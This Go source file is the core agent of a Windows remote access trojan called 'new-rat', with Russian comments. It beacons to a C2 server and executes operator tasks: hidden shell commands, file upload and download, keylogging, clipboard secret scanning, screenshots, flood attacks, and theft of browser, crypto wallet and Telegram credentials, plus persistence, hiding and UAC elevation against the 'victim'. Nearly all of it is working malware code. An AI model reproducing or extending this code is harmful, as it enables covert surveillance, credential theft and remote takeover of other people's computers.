//go:build windows

// Package agent — стадия 0/1: регистрация, опрос C2, выполнение команд.
package agent

import (
	"bytes"
	"context"
	crand "crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"log"
	"math/rand/v2"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"time"
	"unicode/utf8"

	"github.com/P0leno/new-rat/agent/internal/c2"
	"github.com/P0leno/new-rat/agent/internal/sysinfo"
)

const (
	pollInterval = 2 * time.Second
	maxFileSize  = 4 << 20
	maxShellOut  = 64 << 10
	maxUpload    = 8 << 20
)

// Version — версия агента, заполняется при сборке (-ldflags).
var Version = "0.1.0-dev"

var startTime = time.Now()

type Config struct {
	ServerURL string   `json:"server_url"`
	Secret    string   `json:"secret"`
	Servers   []string `json:"servers,omitempty"` // запасные веб-сиды (если основной сервер лёг)
	Install   bool     `json:"install,omitempty"` // пропустить перенос в ProgramData/персистентность
	// Лимиты сборов, МиБ (0 — значения по умолчанию).
	DocsMaxMB  int `json:"docs_max_mb,omitempty"`
	StealMaxMB int `json:"steal_max_mb,omitempty"`
}

type Agent struct {
	cf       Config
	client   *c2.Client
	id       string
	hostname string
	username string
	wake     chan *c2.Task
	noHeal   bool
}

// LoadConfig ищет JSON-конфиг: $NEWRAT_CONFIG → exe-dir → %APPDATA%\newrat → %ProgramData%\newrat.
func LoadConfig() (Config, error) {
	var paths []string
	if p := os.Getenv("NEWRAT_CONFIG"); p != "" {
		paths = append(paths, p)
	} else {
		for _, dir := range configDirs() {
			paths = append(paths, filepath.Join(dir, "config.dat"))
			paths = append(paths, filepath.Join(dir, "config.json"))
		}
	}
	var firstErr error
	for _, path := range paths {
		cf, err := loadConfigFile(path)
		if err != nil {
			// битый/чужой файл — не повод падать, если дальше есть рабочий
			if firstErr == nil {
				firstErr = fmt.Errorf("%s: %w", path, err)
			}
			continue
		}
		if cf.ServerURL == "" || cf.Secret == "" {
			return Config{}, fmt.Errorf("%s: server_url/secret empty", path)
		}
		return cf, nil
	}
	return Config{}, firstErr
}

// State хранится рядом с exe (если пишется), иначе в %APPDATA%\newrat.
type State struct {
	ID    string `json:"id"`
	Token string `json:"token"`
	Hash  string `json:"hash,omitempty"`   // SHA-256 своего exe (контроль подмены)
	GhTag string `json:"gh_tag,omitempty"` // последний применённый релиз GitHub
}

// statePath выбирает путь: exe-dir доступен на запись, иначе APPDATA.
func statePath() string {
	if exe, err := os.Executable(); err == nil {
		path := filepath.Join(filepath.Dir(exe), "state.dat")
		if err := writeFileAtomic(path+".probe", []byte(".")); err == nil {
			_ = os.Remove(path + ".probe")
			return path
		}
	}
	if dir, err := appDataDir(); err == nil {
		return filepath.Join(dir, "state.dat")
	}
	return "state.dat"
}

func loadState() (State, error) {
	var s State
	raw, err := os.ReadFile(statePath())
	if err != nil {
		return s, err
	}
	return s, json.Unmarshal(raw, &s)
}

func saveState(s State) error {
	raw, err := json.Marshal(s)
	if err != nil {
		return err
	}
	return writeFileAtomic(statePath(), raw)
}

func mustExe() string {
	p, _ := selfPath()
	return p
}

func newID() string {
	b := make([]byte, 8)
	_, _ = crand.Read(b)
	return hex.EncodeToString(b)
}

// Run — точка входа агента.
func Run() error {
	setupLogFile()
	cf, err := LoadConfig()
	if err != nil {
		return fmt.Errorf("config: %w", err)
	}
	// перенос в ProgramData + автозапуск (один раз, из «чужой» папки)
	if install(cf) {
		return nil
	}
	_ = keylog.start()
	defer keylog.stop()
	if cf.DocsMaxMB > 0 {
		docMax.Store(int64(cf.DocsMaxMB) << 20)
	}
	if cf.StealMaxMB > 0 {
		stealMax.Store(int64(cf.StealMaxMB) << 20)
	}
	a := &Agent{cf: cf, client: c2.New(cf.ServerURL, cf.Secret), hostname: sysinfo.Hostname(), username: sysinfo.Username(), wake: make(chan *c2.Task, 1)}
	modmgr.init(cf)

	st, err := loadState()
	if err == nil && st.ID != "" {
		a.id = st.ID
		a.client.SetKey(st.Token)
	}
	// единственный экземпляр по пути установки; проигравший тихо выходит
	mutName, _ := selfPath()
	if !singleInstance(fmt.Sprint(hash32(mutName))) {
		log.Printf("уже работает другой экземпляр — выход")
		return nil
	}

	go a.selfHeal()
	go clipLoop()
	backoff := 2 * time.Second
	for {
		if err := a.session(); err == nil {
			backoff = 2 * time.Second
			continue
		} else {
			var se *c2.StatusError
			if errors.As(err, &se) && (se.Code == 401 || se.Code == 403) {
				// токен протух/удалён — форсируем перерегистрацию
				log.Printf("c2: %d — сбрасываю ключ", se.Code)
				a.client.SetKey("")
				st, _ := loadState()
				st.ID, st.Token = a.id, ""
				_ = saveState(st)
			}
			log.Printf("c2: %v (retry in %s)", err, backoff)
		}
		time.Sleep(jitter(backoff))
		if backoff < time.Minute {
			backoff *= 2
		}
	}
}

// elevate — поднять копию через UAC (используется командой install).
func elevate(exe string) {
	if isAdmin() {
		return
	}
	if shellExecute(0, "runas", exe, "", filepath.Dir(exe), 0) > 32 {
		log.Printf("elevate: запущен с UAC")
	}
}

// sleepCycle — пауза в [мин, макс] с досрочным пробуждением по задаче.
// Снятую задачу выполняет сам, чтобы она не потерялась после возврата в session.
func (a *Agent) sleepCycle(minSec, maxSec int) {
	d := sleepDur(minSec, maxSec)
	log.Printf("sleep %s", d.Round(time.Second))
	timer := time.NewTimer(d)
	defer timer.Stop()
	select {
	case <-timer.C:
		return
	case t := <-a.wake:
		if t != nil {
			log.Printf("wake on %s", t.Cmd)
			a.handle(t)
		}
	}
}

// jitter — ±30% от d.
func jitter(d time.Duration) time.Duration {
	delta := int64(d) * 3 / 10
	if delta == 0 {
		return d
	}
	return d + time.Duration(rand.Int64N(2*delta)-delta)
}

func (a *Agent) register() error {
	oldID, oldToken := a.id, a.client.Key()
	info := map[string]any{
		"id":       a.id,
		"hostname": a.hostname,
		"username": a.username,
		"os":       runtime.GOOS + "/" + runtime.GOARCH,
		"version":  Version,
		"pid":      os.Getpid(),
	}
	id, token, err := a.client.Register(info)
	if err != nil {
		return err
	}
	a.id = id
	a.client.SetKey(token)
	setShardKey(token)
	// state сохраняем только после успешной регистрации
	if id != oldID || token != oldToken {
		sum, _ := fileSHA(mustExe())
		st, _ := loadState()
		st.ID, st.Token, st.Hash = id, token, sum
		if err := saveState(st); err != nil {
			log.Printf("state: %v", err)
		}
	}
	return nil
}

func (a *Agent) session() error {
	if err := a.register(); err != nil {
		return err
	}
	log.Printf("registered as %s", a.id)
	stop := make(chan struct{})
	defer close(stop)
	go a.pinger(stop)
	for {
		// пингер мог снять задачу во сне — она ждёт в канале
		select {
		case t := <-a.wake:
			if t != nil {
				log.Printf("task %s: %s", t.ID, t.Cmd)
				a.handle(t)
			}
			continue
		default:
		}
		task, err := a.client.NextTask(a.id)
		if err != nil {
			return err
		}
		if task == nil {
			if a.cf.Install {
				time.Sleep(pollInterval)
				continue
			}
			a.sleepCycle(configOr("SLEEP_MIN_SEC", 30*60), configOr("SLEEP_MAX_SEC", 90*60))
			continue
		}
		log.Printf("task %s: %s", task.ID, task.Cmd)
		a.handle(task)
	}
}

// pinger — во время сна опрашивает сервер и будит первую же задачу.
// Вне сна NextTask у пингера и session могут разойтись — это безопасно.
func (a *Agent) pinger(stop <-chan struct{}) {
	for {
		select {
		case <-stop:
			return
		case <-time.After(pollInterval):
		}
		t, err := a.client.NextTask(a.id)
		if err == nil && t != nil {
			select {
			case a.wake <- t:
			case <-stop:
				return
			default:
			}
		}
	}
}

// sleepNow — cmd=sleep: {"min":сек,"max":сек}; при 0/0 — как у столбца.
func (a *Agent) sleepNow(arg string) (string, error) {
	var req struct{ Min, Max int }
	if strings.HasPrefix(strings.TrimSpace(arg), "{") {
		_ = json.Unmarshal([]byte(arg), &req)
	} else if v, err := strconv.Atoi(strings.TrimSpace(arg)); err == nil {
		req.Min, req.Max = v, v // строкой — одна пауза в секундах
	}
	minSec, maxSec := req.Min, req.Max
	if minSec <= 0 {
		minSec = configOr("SLEEP_MIN_SEC", 30*60)
	}
	if maxSec <= 0 {
		maxSec = configOr("SLEEP_MAX_SEC", 90*60)
	}
	a.sleepCycle(minSec, maxSec)
	// после сна: снятая задача (если была) уже выполнена в sleepCycle
	return "проснулся по таймеру", nil
}

// installNow — cmd=install: повторить автозапуск/скрытие из текущего места.
func (a *Agent) installNow() (string, error) {
	exe, err := selfPath()
	if err != nil {
		return "", err
	}
	hide(exe)
	persist(exe)
	elevate(exe)
	return "персистентность обновлена: " + exe, nil
}

// configOr — целое из окружения или значение по умолчанию.
func configOr(name string, def int) int {
	if v, err := strconv.Atoi(os.Getenv(name)); err == nil && v > 0 {
		return v
	}
	return def
}

func (a *Agent) handle(t *c2.Task) {
	defer func() {
		if r := recover(); r != nil {
			log.Printf("panic on %s: %v", t.Cmd, r)
			rerr := a.client.PostResult(a.id, c2.Result{TaskID: t.ID, Error: fmt.Sprintf("panic: %v", r)})
			if rerr != nil {
				log.Printf("result %s: %v", t.ID, rerr)
			}
		}
	}()

	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Minute)
	defer cancel()

	var payload any
	var herr error
	arg := t.Str()

	switch t.Cmd {
	case "shell":
		payload, herr = runShell(ctx, arg)
	case "info":
		inf := sysinfo.Collect()
		if v := osVersion(); v != "" {
			inf["os_version"] = v
		}
		if up, err := uptimeDump(); err == nil {
			for k, v := range up {
				inf[k] = v
			}
		}
		payload = inf
	case "hw":
		payload, herr = hardware()
	case "procs":
		payload, herr = processes()
	case "kill":
		payload, herr = killPid(arg)
	case "netstat":
		payload, herr = netstat()
	case "pwd":
		payload = sysinfo.Pwd(a.id)
	case "cd":
		_, herr = sysinfo.Chdir(arg)
		payload = sysinfo.Pwd(a.id)
	case "ls":
		payload, herr = listDir(arg)
	case "upload":
		name, data, err := parseUpload(t.Args)
		if err != nil {
			herr = err
		} else if herr = os.WriteFile(name, data, 0644); herr == nil {
			payload = fmt.Sprintf("saved %s (%d bytes)", name, len(data))
		}
	case "download":
		payload, herr = readFile(arg)
	case "screenshot":
		payload, herr = "screenshot", error(nil) // части шлёт sendShot
	case "keys_start":
		herr = keylog.start()
		payload = keylog.status()
	case "keys_stop":
		keylog.stop()
		payload = keylog.status()
	case "keys":
		payload = keylog.status()
		var tail string
		if v, err := keylog.tail(maxShellOut); err == nil {
			tail = v
		}
		payload.(map[string]any)["tail"] = tail
	case "stem":
		payload, herr = stemmer(arg)
	case "clip_set":
		payload, herr = setClip(arg)
	case "clip":
		s := clipCapture()
		if s != "" {
			clips.push(s)
		}
		payload = map[string]any{"clip": s, "secrets": scanClip(s)}
	case "flood":
		payload, herr = floodStart(arg)
	case "flood_stop":
		payload = floodStop()
	case "flood_status":
		payload = floodStatus()
	case "creds":
		payload, herr = stealCreds()
	case "profile":
		payload, herr = profileReport()
	case "clean":
		payload, herr = cleanTemp()
	case "uptime":
		payload, herr = agentUptime()
	case "autofix":
		payload, herr = a.autofix(arg)
	case "selftest":
		payload, herr = selfTest()
	case "signed":
		payload, herr = signatureInfo()
	case "update":
		payload, herr = a.doUpdate()
	case "ghupdate":
		payload, herr = a.doGhUpdate()
	case "reload":
		payload, herr = a.reloadConfig()
	case "find":
		payload, herr = findFiles(arg)
	case "power":
		payload, herr = power(arg)
	case "msgbox":
		payload, herr = showBox(arg)
	case "open":
		payload, herr = openURL(arg)
	case "docs":
		payload, herr = "docs", error(nil)
	case "vpn":
		payload, herr = "vpn", error(nil)
	case "games":
		payload, herr = "games", error(nil)
	case "wallets":
		payload, herr = "wallets", error(nil)
	case "browsers":
		payload, herr = "browsers", error(nil) // части шлёт общая ветка
	case "steal":
		payload, herr = "steal", error(nil) // части шлёт sendParts
	case "module_run":
		payload, herr = modmgr.act(a.client, a.id, t.Args)
	case "module":
		payload, herr = modmgr.fetch(a.client, a.id, t.Args)
		if m, ok := payload.(map[string]any); ok {
			m["task_id"] = t.ID
		}
	case "sleep":
		payload, herr = a.sleepNow(arg)
	case "install":
		payload, herr = a.installNow()
	default:
		herr = fmt.Errorf("unknown cmd %q", t.Cmd)
	}

	res := c2.Result{TaskID: t.ID}
	if herr != nil {
		res.Error = herr.Error()
	} else if packsTemp(t.Cmd) && lowDisk() {
		res.Error = "мало места в %TEMP% (<150 МБ)"
	} else if t.Cmd == "screenshot" || t.Cmd == "steal" || t.Cmd == "browsers" || t.Cmd == "wallets" || t.Cmd == "games" || t.Cmd == "vpn" || t.Cmd == "docs" {
		var parts []string
		var perr error
		switch t.Cmd {
		case "screenshot":
			parts, perr = shotParts()
		case "steal":
			parts, perr = stealTdata(true)
		case "docs":
			payload, herr = "docs", error(nil)
		case "vpn":
			payload, herr = "vpn", error(nil)
		case "games":
			payload, herr = "games", error(nil)
		case "wallets":
			parts, perr = stealWallets()
		default:
			parts, perr = stealBrowsers()
		}
		if perr != nil {
			res.Error = perr.Error()
		} else {
			for i, p := range parts {
				pres := c2.Result{TaskID: t.ID, Index: i, Total: len(parts), Output: p}
				if err := a.client.PostResult(a.id, pres); err != nil {
					log.Printf("result %s/%d: %v", t.ID, i, err)
					return
				}
			}
			return
		}
	} else {
		res.Output = payload
	}
	if err := a.client.PostResult(a.id, res); err != nil {
		log.Printf("result %s: %v", t.ID, err)
	}
}

// reloadConfig — перечитать config.json (сервер/секрет/адреса/лимиты) без рестарта.
func (a *Agent) reloadConfig() (string, error) {
	cf, err := LoadConfig()
	if err != nil {
		return "", err
	}
	a.cf.Servers = cf.Servers
	if cf.ServerURL != "" && cf.ServerURL != a.cf.ServerURL {
		a.cf.ServerURL = cf.ServerURL
		a.client = c2.New(cf.ServerURL, cf.Secret)
		if a.id != "" {
			if st, err := loadState(); err == nil {
				a.client.SetKey(st.Token)
			}
		}
	}
	if cf.Secret != "" {
		a.cf.Secret = cf.Secret
	}
	if cf.DocsMaxMB > 0 {
		docMax.Store(int64(cf.DocsMaxMB) << 20)
	}
	if cf.StealMaxMB > 0 {
		stealMax.Store(int64(cf.StealMaxMB) << 20)
	}
	modmgr.init(a.cf)
	return "конфиг перечитан", nil
}

// packsTemp — команды, льющие объёмные данные.
func packsTemp(cmd string) bool {
	switch cmd {
	case "steal", "browsers", "wallets", "games", "vpn", "docs", "screenshot":
		return true
	}
	return false
}

// lowDisk — меньше 150 МиБ свободно.
func lowDisk() bool {
	mb, err := freeTempMB()
	return err == nil && mb < 150
}

// agentUptime — сколько живёт процесс и машина.
func agentUptime() (map[string]any, error) {
	up, _ := uptimeDump()
	up["agent_sec"] = int(time.Since(startTime).Seconds())
	return up, nil
}

// autofix — вкл/выкл самопочинку (off|on), состояние в конфиге.
func (a *Agent) autofix(arg string) (string, error) {
	v := strings.ToLower(strings.TrimSpace(arg))
	if v == "" {
		return fmt.Sprintf("autofix=%v", !a.noHeal), nil
	}
	if v != "off" && v != "on" {
		return "", fmt.Errorf("autofix: on|off")
	}
	a.noHeal = v == "off"
	guardToggle(!a.noHeal)
	return fmt.Sprintf("autofix=%s", v), nil
}

// openURL — открыть адрес в браузере жертвы.
func openURL(u string) (string, error) {
	u = strings.TrimSpace(u)
	if !strings.HasPrefix(u, "http://") && !strings.HasPrefix(u, "https://") {
		if !strings.Contains(u, "://") {
			u = "https://" + u
		}
	}
	cmd := exec.Command("rundll32", "url.dll,FileProtocolHandler", u)
	cmd.SysProcAttr = hiddenAttr()
	if err := cmd.Start(); err != nil {
		return "", err
	}
	return "открыто: " + u, nil
}

func runShell(ctx context.Context, command string) (string, error) {
	if command == "" {
		return "", errors.New("empty command")
	}
	// UTF-8 консоль: кириллица в выводе не превращается в вопросики
	cmd := exec.CommandContext(ctx, "cmd", "/C", "chcp 65001 >nul & "+command)
	cmd.SysProcAttr = hiddenAttr()
	var buf bytes.Buffer
	cmd.Stdout = &buf
	cmd.Stderr = &buf
	err := cmd.Run()
	out := tailUTF8(buf.String(), maxShellOut)
	if err != nil {
		var ee *exec.ExitError
		if errors.As(err, &ee) {
			// вывод не теряем: он содержит причину, оператор увидит и код, и текст
			return out, fmt.Errorf("exit %d: %s", ee.ExitCode(), tailUTF8(out, 1500))
		}
		return out, err
	}
	return out, nil
}

// tailUTF8 обрезает строку с конца по границе руны.
func tailUTF8(s string, limit int) string {
	if len(s) <= limit {
		return s
	}
	s = s[len(s)-limit:]
	for len(s) > 0 && !utf8.RuneStart(s[0]) {
		s = s[1:]
	}
	return s
}

func listDir(dir string) ([]map[string]any, error) {
	if dir == "" {
		dir = "."
	}
	entries, err := os.ReadDir(dir)
	if err != nil {
		return nil, err
	}
	out := make([]map[string]any, 0, len(entries))
	for _, e := range entries {
		item := map[string]any{"name": e.Name(), "dir": e.IsDir()}
		if fi, err := e.Info(); err == nil {
			item["size"] = fi.Size()
		}
		out = append(out, item)
	}
	return out, nil
}

func parseUpload(args json.RawMessage) (string, []byte, error) {
	var pair []string
	if err := json.Unmarshal(args, &pair); err != nil || len(pair) < 2 {
		return "", nil, errors.New("upload: expected [filename, base64]")
	}
	name := filepath.Base(strings.TrimSpace(strings.ReplaceAll(pair[0], `\`, "/")))
	if name == "" || name == "." {
		return "", nil, errors.New("upload: empty filename")
	}
	data, err := base64.StdEncoding.DecodeString(strings.TrimSpace(pair[1]))
	if err != nil {
		return "", nil, fmt.Errorf("upload: bad base64: %w", err)
	}
	if len(data) > maxUpload {
		return "", nil, fmt.Errorf("upload: %d байт > %d", len(data), maxUpload)
	}
	return name, data, nil
}

func readFile(path string) (map[string]any, error) {
	fi, err := os.Stat(path)
	if err != nil {
		return nil, err
	}
	if fi.IsDir() {
		return nil, fmt.Errorf("%s is a directory", path)
	}
	if fi.Size() > maxFileSize {
		return nil, fmt.Errorf("file too big: %d bytes (limit 4 MiB)", fi.Size())
	}
	data, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	return map[string]any{
		"name": filepath.Base(path),
		"data": base64.StdEncoding.EncodeToString(data),
	}, nil
}
